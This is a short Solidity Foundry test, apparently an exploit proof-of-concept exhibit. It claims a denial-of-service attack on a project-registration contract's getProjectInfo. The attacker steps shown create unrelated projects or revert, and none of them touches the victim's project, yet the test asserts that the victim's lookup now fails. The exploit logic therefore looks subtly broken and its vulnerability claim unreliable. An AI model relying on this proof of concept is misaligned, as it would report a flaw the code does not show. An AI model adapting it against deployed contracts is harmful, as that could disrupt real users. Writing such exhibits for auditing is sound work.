// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("victimProject");
        _createProject(VICTIM, pid, "a", "b");

        vm.prank(VICTIM);
        bool okBefore = _probe(
            "getProjectInfo",
            address(blueprint),
            abi.encodeWithSelector(blueprint.getProjectInfo.selector, pid)
        );
        assertTrue(okBefore, "probe before failed");

        _attack(pid);

        vm.prank(VICTIM);
        bool okAfter = _probe(
            "getProjectInfo",
            address(blueprint),
            abi.encodeWithSelector(blueprint.getProjectInfo.selector, pid)
        );
        assertFalse(okAfter, "DoS did not occur");
    }

    function _createProject(address user, bytes32 pid, string memory prop, string memory url) private {
        vm.prank(user);
        blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
    }

    function _attack(bytes32 pid) private {
        vm.startPrank(ATTACKER);
        // Empty strings must revert
        vm.expectRevert();
        blueprint.createProjectIDAndDeploymentRequest(keccak256("new1"), "", "");

        // Dust strings accepted on a fresh project
        blueprint.createProjectIDAndDeploymentRequest(keccak256("new2"), "a", "b");

        // Reusing victim's projectId reverts (newProject modifier)
        vm.expectRevert();
        blueprint.createProjectIDAndDeploymentRequest(pid, "a", "b");
        vm.stopPrank();
    }
}
